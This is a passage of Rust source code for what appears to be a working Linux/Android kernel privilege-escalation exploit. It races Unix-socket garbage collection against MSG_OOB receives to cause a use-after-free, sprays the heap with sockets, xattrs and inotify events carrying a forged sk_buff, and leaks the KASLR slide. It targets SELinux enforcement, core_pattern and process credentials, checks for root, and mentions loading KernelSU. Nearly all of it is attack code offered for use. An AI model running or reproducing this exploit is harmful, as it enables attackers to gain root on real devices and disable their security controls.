                        let _ = recv(g[0], b.as_mut_ptr() as *mut c_void, 1, MSG_DONTWAIT);
                    }
                }
            }
            prep.free_sandwich();
            let mut shrunk = false;
            if gate_ms > 0 {
                let gate = "/data/local/tmp/ek53361_gate";
                let done = "/data/local/tmp/ek53361_done";
                let _ = std::fs::remove_file(done);
                let ok = std::fs::write(gate, b"1").is_ok();
                let t0 = mono_ns();
                let timeout = gate_ms as i64 * 1_000_000;
                while mono_ns() - t0 < timeout {
                    if std::path::Path::new(done).exists() {
                        shrunk = true;
                        break;
                    }
                }
                let _ = std::fs::remove_file(done);
                let _ = std::fs::remove_file(gate);
                println!(
                    "[chain2] shrink gate ok={ok} shrunk={shrunk} waited_us={}",
                    (mono_ns() - t0) / 1000
                );
            }
            let armed = arm_uhid(&mut carrier_fds, &blob1);
            println!("[chain2] uhid carriers armed={armed} fake2_written");
            fire = !dry && (shrunk || unsafe_oob) && (oracle || unsafe_oob);
            if fire && oracle {
                let (hit, byte) = oracle_peek(victim, "/data/local/tmp/maplog.txt", target, 500);
                println!("[chain2] oracle peek byte=0x{byte:02x} datap_is_target={hit}");
                fire = hit;
                if !hit {
                    println!("[chain2] oracle miss — dangerous recv skipped, no panic");
                } else if peek_only {
                    println!("[chain2] PEEK-ONLY: slot confirmed ours; destructive recv suppressed");
                    fire = false;
                }
            }
        }

        if fire {
            if hidleak {
                let _ = crate::traceleak::enable_kmalloc();
            }
            let mut rb = [0u8; 1];
            let r = unsafe {
                recv(
                    victim,
                    rb.as_mut_ptr() as *mut c_void,
                    1,
                    MSG_OOB | MSG_DONTWAIT,
                )
            };
            let e = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
            // Self-clean policy: arbitrary writes use users=2, so the DGRAM
            // socket still owns the host and frees it exactly once; no
            // keeper is needed.  The safegate's decrement uses the non-slab
            // anchor fake, whose wrong-cache free is refused, and the
            // victim's oob_skb is already NULL; it can also exit.  Only the
            // page-anchor/uaf paths still need the fd holder.
            let need_keeper = if wtarget != 0 {
                false
            } else if safegate && !skbhost {
                false
            } else {
                true
            };
            if need_keeper {
                let keeper_ok = spawn_keeper();
                if !keeper_ok {
                    keeper_loop();
                }
            }
            if hidleak && skbhost {
                use std::io::Write;
                // First action after the free: one write() on a pre-opened
                // /dev/uhid triggers uhid_dev_create2 -> hid_allocate_device
                // (kmalloc-8k).  No logging or fsync before this.
                let w = if let Some(f) = hid_fd.as_mut() {
                    f.write_all(&hid_ev).is_ok()
                } else {
                    false
                };
                uafmark("hid_dev_created");
                    if let Some(ev) = crate::traceleak::wait_ptr(a, 500) {
                        println!(
                            "[hidleak] alloc at A: site=0x{:x} req={} alloc={} writable={w}",
                            ev.site, ev.req, ev.alloc
                        );
                    } else {
                        println!("[hidleak] no kmalloc record at A (writable={w})");
                    }
                    if let Some(sv) = skb_sv {
                        let mut buf = vec![0u8; 0x1C00];
                        let n = unsafe {
                            recv(
                                sv[0],
                                buf.as_mut_ptr() as *mut c_void,
                                buf.len(),
                                MSG_PEEK | MSG_DONTWAIT,
                            )
                        };
                        let g = |o: usize| u64::from_le_bytes(buf[o..o + 8].try_into().unwrap());
                        println!(
                            "[hidleak] peek n={n} bus=0x{:x} d0=0x{:x} d8=0x{:x} dev18d0=0x{:x} dev18d8=0x{:x} dev18e0=0x{:x}",
                            u16::from_le_bytes([buf[0x34], buf[0x35]]),
                            g(0),
                            g(8),
                            g(0x18d0),
                            g(0x18d8),
                            g(0x18e0)
                        );
                    }
                uafmark("hid_leaked");
            }
            if skbhost && !hidleak {
                uafmark("recv_done");
            }
            if skbhost && wtarg_name.starts_with("credchild:") {
                match std::fs::read_to_string(format!("/proc/{cred_cpid}/status")) {
                    Ok(t) => {
                        let mut uid = String::new();
                        let mut gid = String::new();
                        let mut cap = String::new();
                        for l in t.lines() {
                            if l.starts_with("Uid:") { uid = l.trim().to_string(); }
                            if l.starts_with("Gid:") { gid = l.trim().to_string(); }
                            if l.starts_with("CapEff:") { cap = l.trim().to_string(); }
                        }
                        println!("[credchild-live] pid={cred_cpid} {uid} {gid} {cap}");
                    }
                    Err(_) => println!("[credchild-live] pid={cred_cpid} status unreadable (child gone?)"),
                }
                uafmark("credchild_live_checked");
                let tok = cred_token.clone().unwrap_or_default();
                let _ = std::fs::write(format!("/data/local/tmp/credchild_go_{tok}"), b"1");
                println!("[credchild] go marker written for {cred_cpid} (token {tok})");
                // Keep the exploit process alive until the root child finishes
                // its post chain (KSU load + ksud).  Without this wait the app
                // sees the chain exit before the actual outcome is known.
                extern "C" {
                    fn waitpid(pid: i32, status: *mut i32, options: i32) -> i32;
                }
                let mut wstatus: i32 = 0;
                let wr = unsafe { waitpid(cred_cpid, &mut wstatus, 0) };
                println!("[credchild] waitpid={wr} status={wstatus}");
            }
            if skbhost && wtarg_name == "cred8e" {
                let tok = cred_token.clone().unwrap_or_default();
                let _ = std::fs::write(format!("/data/local/tmp/credchild_go_{tok}"), b"1");
                println!("[cred] go marker written for child; T=0x{wtarget:x}");
                uafmark("cred_go");
            }
            if skbhost && wtarg_name.starts_with("cred") && wtarg_name != "cred8e" && !wtarg_name.starts_with("credchild:") {
                let u = unsafe { getuid() };
                let e = unsafe { syscall(175 /* geteuid */) };
                println!("[cred] after hit: getuid={u} geteuid={e} T=0x{wtarget:x}");
                uafmark("cred_checked");
            }
            if skbhost && wtarget != 0 {
                let pat = std::fs::read("/proc/sys/kernel/core_pattern").unwrap_or_default();
                println!(
                    "[wtarg] after hit: core_pattern={:?} enforce={:?}",
                    String::from_utf8_lossy(&pat),
                    std::fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default()
                );
                uafmark("wtarg_checked");
            }
            if (keyhost || skbhost) && !hidleak {
                if let Ok(t) = std::fs::read_to_string("/sys/kernel/tracing/per_cpu/cpu0/trace") {
                    let me = format!("-{} ", std::process::id());
                    let cons: Vec<&str> = t
                        .lines()
                        .filter(|l| l.contains(&me) && l.contains("consume:"))
                        .collect();
                    for l in cons.iter().rev().take(3) {
                        println!("[keyhost] trace:{}", l);
                    }
                }
            }
            if skbhost && !hidleak {
                uafmark("reclaim_send_begin");
                let pat = vec![0xA5u8; 0x1C00];
                let heads =
                    crate::traceleak::send_and_find_heads(&skb_reclaim_socks, &pat, skb_site);
                uafmark("reclaim_sent");
                let hit = heads.iter().any(|&p| p == a);
                println!(
                    "[skbhost] reclaim heads={} (first=0x{:x}) matches_A={}",
                    heads.len(),
                    heads.first().copied().unwrap_or(0),
                    hit
                );
                uafmark("reclaim_checked");
            }
            if let Some(serial) = key_serial {
                let mut kb = vec![0u8; 0x1FE8];
                let n = crate::traceleak::keyctl_read(serial, &mut kb);
                let g = |o: usize| u64::from_le_bytes(kb[o..o + 8].try_into().unwrap());
                println!(
                    "[keyhost] post-recv n={n} d0=0x{:016x} d10=0x{:016x} fp@1000=0x{:016x}",
                    g(0),
                    g(0x10),
                    g(0x1000)
                );
                let pat = vec![0xA5u8; 0x1C00];
                let mut sent = 0usize;
                for sv in &key_socks {
                    let r = unsafe {
                        send(
                            sv[1],
                            pat.as_ptr() as *const c_void,
                            pat.len(),
                            MSG_NOSIGNAL,
                        )
                    };
                    if r == pat.len() as isize {
                        sent += 1;
                    }
                }
                println!("[keyhost] reclaim datagrams sent={sent}/{}", key_socks.len());
                let mut kb2 = vec![0u8; 0x1FE8];
                let n2 = crate::traceleak::keyctl_read(serial, &mut kb2);
                let h = |o: usize| u64::from_le_bytes(kb2[o..o + 8].try_into().unwrap());
                println!(
                    "[keyhost] after reclaim n={n2} d0=0x{:016x} d10=0x{:016x} d18=0x{:016x} fp@1000=0x{:016x}",
                    h(0),
                    h(0x10),
                    h(0x18),
                    h(0x1000)
                );
            }
            // The detached keeper forked right after the recv already holds
            // this process's fds; no second fork is needed here.
            // UAF stage first: the page was freed by the recv above, so the
            // datagram spray must run before any other syscall that could
            // allocate the 16 KB page.
            if uaf_probe {
                let _ = uaf_page_probe(&mut anchor.a, &forge, &uaf_socks);
                // The detached keeper already holds the anchor and the
                // pre-created uaf_socks, so the parent's exit cannot release
                // the live forged page.
                std::mem::forget(std::mem::take(&mut uaf_socks));
            }
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata("/proc/sys/kernel/core_pattern")
                .map(|m| m.permissions().mode() & 0o7777)
                .unwrap_or(0);
            let readable = std::fs::read("/proc/sys/kernel/core_pattern").is_ok();
            let writable = std::fs::OpenOptions::new()
                .write(true)
                .open("/proc/sys/kernel/core_pattern")
                .is_ok();
            println!(
                "[chain2] MSG_OOB r={r} errno={e} core_pattern_mode={mode:o} readable={readable} writable={writable}"
            );
        } else if !dry {
            println!("[chain2] MSG_OOB skipped (safe: shrink/oracle not confirmed, or --oracle not enabled)");
        }
        if safegate && !fire && !dry {
            // The GC purge happened but the carrier spray missed S's page.
            // This is a stochastic miss, not a hard failure: release this
            // victim and let the same chain2 process try the next attempt.
            // Drop the carriers now (coui69 kept them until the next gate,
            // and the 8192 extra fds pushed prepare() over the fd limit).
            unsafe {
                close(victim);
            }
            drop(std::mem::take(&mut carrier_fds));
            prep.cleanup();
            continue;
        }
        println!(
            "[chain2] summary attempts={a_i} purged={purged_count} gate_true={gate_true_count} gate_false={gate_false_count} inpage_max={inpage_max}"
        );
        let _ = &carrier_fds;
        unsafe {
            close(victim);
        }
        prep.cleanup();
        return;
    }
    println!(
        "[chain2] summary attempts={attempts} purged={purged_count} gate_true={gate_true_count} gate_false={gate_false_count} inpage_max={inpage_max}"
    );
    println!("[chain2] no confirmed gate in {attempts} attempts (purged={purged_count})");
}

/// Extract the last `limit` page free/alloc lines from a text trace snapshot,
/// optionally restricted to one CPU.
fn page_trace_lines(text: &str, cpu: Option<usize>, alloc: bool, limit: usize) -> Vec<String> {
    let mut v = Vec::new();
    for line in text.lines().rev() {
        let hit = if alloc {
            line.contains("mm_page_alloc:")
        } else {
            line.contains("mm_page_free:") || line.contains("mm_page_free_batched:")
        };
        if !hit {
            continue;
        }
        if let Some(c) = cpu {
            if !line.contains(&format!("[{c:03}]")) {
                continue;
            }
        }
        v.push(line.trim().to_string());
        if v.len() >= limit {
            break;
        }
    }
    v.reverse();
    v
}

fn page_pfn(line: &str) -> Option<u64> {
    let i = line.find("pfn=")? + 4;
    let hex = line[i..].split_whitespace().next()?;
    u64::from_str_radix(hex.trim_start_matches("0x"), 16).ok()
}


struct Bar {
    n: AtomicUsize,
}
impl Bar {
    fn wait(&self) {
        self.n.fetch_add(1, Ordering::SeqCst);
        while self.n.load(Ordering::SeqCst) < 2 {
            std::hint::spin_loop();
        }
    }
}

struct Ctx {
    receiver: AtomicI32,
    victim: AtomicI32,
    kw: u64,
    gc: u64,
    bar: Bar,
    purged: AtomicUsize,
}

fn trigger_gc() {
    let s = unsafe { socket(AF_UNIX, SOCK_STREAM, 0) };
    if s >= 0 {
        unsafe {
            close(s);
        }
    }
}

fn sync_unix_gc_lock() {
    let mut sv = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, sv.as_mut_ptr()) } == 0 {
        let _ = send_data_fds(sv[0], b"X", &[sv[0]]);
        unsafe {
            close(sv[0]);
            close(sv[1]);
        }
    }
}

fn send_byte(fd: c_int) -> bool {
    let b = b'X';
    unsafe { send(fd, &b as *const u8 as *const c_void, 1, MSG_NOSIGNAL) == 1 }
}

pub struct Prep {
    pub receiver: c_int,
    pub victim_peer: c_int,
    pub sandwich: [c_int; 2],
    pub groom: Vec<[c_int; 2]>,
    pub oob_addr: u64,
}

impl Prep {
    fn cleanup(mut self) {
        self.close_all();
    }
    fn close_all(&mut self) {
        if self.victim_peer >= 0 {
            unsafe {
                close(self.victim_peer);
            }
            self.victim_peer = -1;
        }
        for k in 0..2 {
            if self.sandwich[k] >= 0 {
                unsafe {
                    close(self.sandwich[k]);
                }
                self.sandwich[k] = -1;
            }
        }
        self.free_grooms();
    }
    fn free_sandwich(&mut self) {
        for k in 0..2 {
            if self.sandwich[k] >= 0 {
                unsafe {
                    close(self.sandwich[k]);
                }
                self.sandwich[k] = -1;
            }
        }
    }
    fn free_grooms(&mut self) {
        for g in self.groom.drain(..) {
            unsafe {
                close(g[0]);
                close(g[1]);
            }
        }
    }
}

/// Build: groom skb cache, OOB sandwich on the victim peer, 1900-chain cycle.
pub fn prepare(prep_only_race: bool, probe_oob: bool) -> Option<Prep> {
    let mut vp = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, vp.as_mut_ptr()) } != 0 {
        return None;
    }
    let victim_sock = vp[0];

    // skb cache saturation (official NUM_GROOM_SOCKETS x NUM_GROOM_SKBS).
    let mut groom: Vec<[c_int; 2]> = Vec::with_capacity(GROOM_SOCKS);
    for _ in 0..GROOM_SOCKS {
        let mut sv = [0i32; 2];
        if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, sv.as_mut_ptr()) } != 0 {
            break;
        }
        for _ in 0..GROOM_SKBS {
            send_byte(sv[1]);
        }
        groom.push(sv);
    }

    // OOB sandwich: 16 skbs, one MSG_OOB byte on the victim peer, 16 skbs.
    let mut sw = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, sw.as_mut_ptr()) } != 0 {
        unsafe {
            close(vp[0]);
            close(vp[1]);
        }
        for g in &groom {
            unsafe {
                close(g[0]);
                close(g[1]);
            }
        }
        return None;
    }
    for _ in 0..SANDWICH {
        send_byte(sw[1]);
    }
    let ob = b'X';
    unsafe {
        let _ = send(
            vp[1],
            &ob as *const u8 as *const c_void,
            1,
            MSG_OOB | MSG_NOSIGNAL,
        );
    }
    // Fill the rest of the OOB skb's slab with sandwich skbs IMMEDIATELY.
    // The probe below is slow (tracefs setup plus raw-trace reads with short
    // sleeps); running it between the two sandwich halves left the OOB slab
    // with ~16 free 256-byte slots for milliseconds, and foreign skbs on
    // CPU0 filled them.  Those foreign skbs then kept the slab from ever
    // being discarded at release — the `kfree_page>0 but inpage=0`
    // signature.  The peek probe is equally valid after the slab is full.
    for _ in 0..SANDWICH {
        send_byte(sw[1]);
    }
    // Learn the OOB skb's address while it is still a live queue entry; this
    // is the only safe place for the copy-tracepoint probe.
    let mut oob_addr = 0u64;
    if probe_oob {
        oob_addr = crate::traceleak::probe_live_oob(vp[0]);
        println!("[chain2] live OOB probe S=0x{oob_addr:x}");
    }

    // 1900-socket DGRAM chain cycle.
    let mut chain: Vec<[i32; 2]> = Vec::with_capacity(NUM_CHAIN);
    for _ in 0..NUM_CHAIN {
        let mut sv = [0i32; 2];
        if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, sv.as_mut_ptr()) } != 0 {
            unsafe {
                close(vp[0]);
                close(vp[1]);
                close(sw[0]);
                close(sw[1]);
            }
            for c in &chain {
                unsafe {
                    close(c[0]);
                    close(c[1]);
                }
            }
            return None;
        }
        chain.push(sv);
    }
    let mut ok = send_data_fds(chain[0][1], b"X", &[victim_sock]);
    ok = ok && send_data_fds(chain[NUM_CHAIN - 1][1], b"X", &[victim_sock]);
    for i in 0..NUM_CHAIN - 1 {
        if !ok {
            break;
        }
        ok = ok && send_data_fds(chain[i + 1][1], b"X", &[chain[i][0]]);
    }
    ok = ok && send_data_fds(vp[1], b"X", &[chain[NUM_CHAIN - 1][0]]);
    if !ok {
        unsafe {
            close(vp[0]);
            close(vp[1]);
            close(sw[0]);
            close(sw[1]);
        }
        for c in &chain {
            unsafe {
                close(c[0]);
                close(c[1]);
            }
        }
        for g in &groom {
            unsafe {
                close(g[0]);
                close(g[1]);
            }
        }
        return None;
    }
    for c in &chain {
        unsafe {
            close(c[1]);
        }
    }
    for i in 0..NUM_CHAIN - 1 {
        unsafe {
            close(chain[i][0]);
        }
    }
    unsafe {
        close(victim_sock);
    }
    let _ = prep_only_race;
    Some(Prep {
        receiver: chain[NUM_CHAIN - 1][0],
        victim_peer: vp[1],
        sandwich: sw,
        groom,
        oob_addr,
    })
}

fn gc_thread(c: Arc<Ctx>) {
    pin_cpu(0);
    c.bar.wait();
    trigger_gc();
    unsafe {
        let _ = sched_yield();
    }
}

fn recv_thread(c: Arc<Ctx>) {
    pin_cpu(1);
    c.bar.wait();
    busywait_ns(c.kw as i64);
    trigger_gc();
    sync_unix_gc_lock();
    busywait_ns(c.gc as i64);
    let victim = recv_fd(c.receiver.load(Ordering::Relaxed), MSG_PEEK | MSG_DONTWAIT);
    if victim >= 0 {
        c.victim.store(victim, Ordering::Relaxed);
        unsafe {
            close(c.receiver.load(Ordering::Relaxed));
        }
        let mut b = 0u8;
        let r = unsafe {
            recv(
                victim,
                &mut b as *mut u8 as *mut c_void,
                1,
                MSG_PEEK | MSG_DONTWAIT,
            )
        };
        if r < 0 {
            c.purged.store(1, Ordering::Release);
        }
    } else {
        unsafe {
            close(c.receiver.load(Ordering::Relaxed));
        }
    }
    sync_unix_gc_lock();
    if c.victim.load(Ordering::Relaxed) >= 0 && c.purged.load(Ordering::Acquire) == 0 {
        let mut b = 0u8;
        let r = unsafe {
            recv(
                c.victim.load(Ordering::Relaxed),
                &mut b as *mut u8 as *mut c_void,
                1,
                MSG_PEEK | MSG_DONTWAIT,
            )
        };
        if r < 0 {
            c.purged.store(1, Ordering::Release);
        }
    }
}

/// Run one race.  Returns (victim_fd, purged).
fn race(prep: &Prep, kw: u64, gc: u64) -> (c_int, bool) {
    let c = Arc::new(Ctx {
        receiver: AtomicI32::new(prep.receiver),
        victim: AtomicI32::new(-1),
        kw,
        gc,
        bar: Bar {
            n: AtomicUsize::new(0),
        },
        purged: AtomicUsize::new(0),
    });
    let c1 = c.clone();
    let h1 = std::thread::spawn(move || gc_thread(c1));
    let c2 = c.clone();
    let h2 = std::thread::spawn(move || recv_thread(c2));
    let _ = h1.join();
    let _ = h2.join();
    (
        c.victim.load(Ordering::Acquire),
        c.purged.load(Ordering::Acquire) != 0,
    )
}

fn clean(v: &[u8]) -> bool {
    v.iter().all(|&b| b != 0x00 && b != 0x2f)
}

fn put_u16(buf: &mut [u8], off: usize, v: u16) {
    buf[off..off + 2].copy_from_slice(&v.to_le_bytes());
}
fn put_u32(buf: &mut [u8], off: usize, v: u32) {
    buf[off..off + 4].copy_from_slice(&v.to_le_bytes());
}
fn put64(buf: &mut [u8], off: usize, v: u64) {
    buf[off..off + 8].copy_from_slice(&v.to_le_bytes());
}
fn put32(buf: &mut [u8], off: usize, v: u32) {
    buf[off..off + 4].copy_from_slice(&v.to_le_bytes());
}

/// Build the crafted inotify name (0xcd bytes; object name[] @0x20).
pub fn build_name(slide: u64, target_link: u64) -> Option<Vec<u8>> {
    let destr = LINKED_DO_NI_SYSCALL.wrapping_add(slide);
    let target = target_link.wrapping_add(slide);
    if !clean(&destr.to_le_bytes()) {
        return None;
    }
    // Choose a clean end value E such that head = target-0x20-E is clean.
    let mut head = 0u64;
    let mut endv = 0u32;
    let mut found = false;
    for cand in [
        0x01010101u32,
        0x01010102,
        0x01020101,
        0x01010201,
        0x02010101,
        0x01020102,
        0x01010103,
        0x03010101,
    ] {
        let h = target.wrapping_sub(0x20).wrapping_sub(cand as u64);
        if clean(&h.to_le_bytes()) && clean(&cand.to_le_bytes()) {
            head = h;
            endv = cand;
            found = true;
            break;
        }
    }
    if !found {
        return None;
    }
    let mut name = vec![0x01u8; 0xcd];
    put32(&mut name, 0x20, 0x01010101); // consumed
    put64(&mut name, 0x38, 0x0101010101010101); // _skb_refdst (odd)
    put64(&mut name, 0x40, destr); // destructor
    put32(&mut name, 0x50, 0x01010101); // len == consumed
    name[0x5e] = 0x01; // cloned=1, nohdr=0, pp_recycle=0
    put32(&mut name, 0xb4, endv); // end
    put64(&mut name, 0xb8, head); // head
    put64(&mut name, 0xc0, 0x0101010101010101); // data (invalid -> EFAULT)
    name[0xcc] = 0x01; // users low byte; NUL at 0xed; zero tail
    if !name.iter().all(|&b| b != 0 && b != b'/') {
        return None;
    }
    Some(name)
}

fn xattr_groom(path: &std::path::Path, rounds: usize) {
    let z = vec![0u8; 0xf8];
    let cpath = std::ffi::CString::new(path.to_str().unwrap_or("")).ok();
    let cname = std::ffi::CString::new("user.cve").ok();
    if let (Some(p), Some(n)) = (cpath, cname) {
        for _ in 0..rounds {
            unsafe {
                let _ = setxattr(
                    p.as_ptr(),
                    n.as_ptr(),
                    z.as_ptr() as *const c_void,
                    z.len(),
                    0,
                );
            }
        }
    }
}

/// Spray inotify events carrying the crafted name.  Returns the inotify fd.
fn spray_events(dir: &std::path::Path, name: &[u8], cycles: usize) -> Option<c_int> {
    use std::os::unix::ffi::OsStrExt;
    let ifd = unsafe { inotify_init1(O_NONBLOCK) };
    if ifd < 0 {
        return None;
    }
    let cdir = std::ffi::CString::new(dir.to_str()?).ok()?;
    // IN_CREATE|IN_MODIFY|IN_CLOSE_WRITE|IN_DELETE
    let wd = unsafe { inotify_add_watch(ifd, cdir.as_ptr() as *const c_char, 0x30a) };
    if wd < 0 {
        unsafe {
            close(ifd);
        }
        return None;
    }
    let fname = std::ffi::OsStr::from_bytes(name).to_os_string();
    let path = dir.join(&fname);
    for _ in 0..cycles {
        if std::fs::File::create(&path).is_ok() {
            let _ = std::fs::remove_file(&path);
        } else {
            break;
        }
    }
    Some(ifd)
}

fn core_pattern_mode() -> u32 {
    match std::fs::metadata("/proc/sys/kernel/core_pattern") {
        Ok(m) => {
            use std::os::unix::fs::PermissionsExt;
            m.permissions().mode() & 0o7777
        }
        Err(_) => 0,
    }
}

pub fn chain(args: &[String]) {
    raise_nofile(20_000);
    let mut attempts = 30u32;
    let mut dry = false;
    let mut slide_override = 0u64;
    let mut cycles = 4000usize;
    let mut target = String::from("selinux");
    let mut i = 0;
    while i + 1 < args.len() {
        match args[i].as_str() {
            "--attempts" => attempts = args[i + 1].parse().unwrap_or(attempts),
            "--dry" => dry = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--slide" => slide_override = args[i + 1].parse().unwrap_or(0),
            "--cycles" => cycles = args[i + 1].parse().unwrap_or(cycles),
            "--target" => target = args[i + 1].clone(),
            _ => {}
        }
        i += 1;
    }
    let slide = if slide_override != 0 {
        slide_override
    } else {
        match crate::leak::kaslr_slide(crate::profile::get().worker_cfi_link) {
            Ok((s, _, _)) => s,
            Err(e) => {
                println!("[chain] KASLR leak failed: {e}");
                return;
            }
        }
    };
    let target_link = match target.as_str() {
        "selinux" => crate::profile::get().selinux_link,
        "coremode" => crate::profile::get().target_link,
        other => match u64::from_str_radix(other.trim_start_matches("0x"), 16) {
            Ok(v) => v,
            Err(_) => {
                println!("[chain] bad --target {other}");
                return;
            }
        },
    };
    println!(
        "[chain] target={target} addr=0x{:x}",
        target_link.wrapping_add(slide)
    );
    let name = match build_name(slide, target_link) {
        Some(n) => n,
        None => {
            println!("[chain] crafted name has forbidden bytes (slide-dependent); abort");
            return;
        }
    };
    println!("[chain] name len={} mode_before={:o}", name.len(), core_pattern_mode());

    let dir = std::path::PathBuf::from("/data/local/tmp/ek53361_chain");
    let _ = std::fs::create_dir_all(&dir);
    let xf = dir.join("groom.bin");
    let _ = std::fs::File::create(&xf);

    let mut rng: u64 = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0x9e3779b97f4a7c15);
    let mut next = || {
        rng ^= rng << 13;
        rng ^= rng >> 7;
        rng ^= rng << 17;
        rng
    };

    for a in 1..=attempts {
        let kw = 2_000 + next() % 8_000;
        let gc = 4_000 + next() % 36_000;
        let prep = match prepare(true, false) {
            Some(p) => p,
            None => {
                println!("[chain] prepare failed");
                return;
            }
        };
        let (victim, purged) = race(&prep, kw, gc);
        if victim < 0 || !purged {
            if victim >= 0 {
                unsafe {
                    close(victim);
                }
            }
            prep.cleanup();
            if a % 5 == 0 {
                println!("[chain] attempt {a} miss (kw={kw} gc={gc})");
            }
            continue;
        }
        println!("[chain] attempt {a} PURGED (kw={kw} gc={gc}) — spraying");

        // Release the sandwich skbs and the groom cache.
        let mut b = [0u8; 1];
        for _ in 0..SANDWICH {
            unsafe {
                let _ = recv(
                    prep.sandwich[0],
                    b.as_mut_ptr() as *mut c_void,
                    1,
                    MSG_DONTWAIT,
                );
            }
        }
        unsafe {
            close(prep.sandwich[0]);
            close(prep.sandwich[1]);
        }
        for (idx, g) in prep.groom.iter().enumerate() {
            if idx < 2 {
                for _ in 0..GROOM_SKBS {
                    unsafe {
                        let _ = recv(g[0], b.as_mut_ptr() as *mut c_void, 1, MSG_DONTWAIT);
                    }
                }
            }
        }

        pin_cpu(0);
        xattr_groom(&xf, 1500);
        let ifd = spray_events(&dir, &name, cycles);
        println!("[chain] sprayed events={} mode_now={:o}", cycles * 2, core_pattern_mode());

        if !dry {
            let mut rb = [0u8; 1];
            let r = unsafe {
                recv(
                    victim,
                    rb.as_mut_ptr() as *mut c_void,
                    1,
                    MSG_OOB | MSG_DONTWAIT,
                )
            };
            let e = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
            let readable = std::fs::read("/proc/sys/kernel/core_pattern").is_ok();
            println!(
                "[chain] MSG_OOB recv r={r} errno={e} core_pattern_readable={readable} mode_after={:o}",
                core_pattern_mode()
            );
        }
        if let Some(fd) = ifd {
            unsafe {
                close(fd);
            }
        }
        let _ = std::fs::remove_dir_all(&dir);
        unsafe {
            close(victim);
        }
        prep.cleanup();
        return;
    }
    println!("[chain] no purge in {attempts} attempts");
}
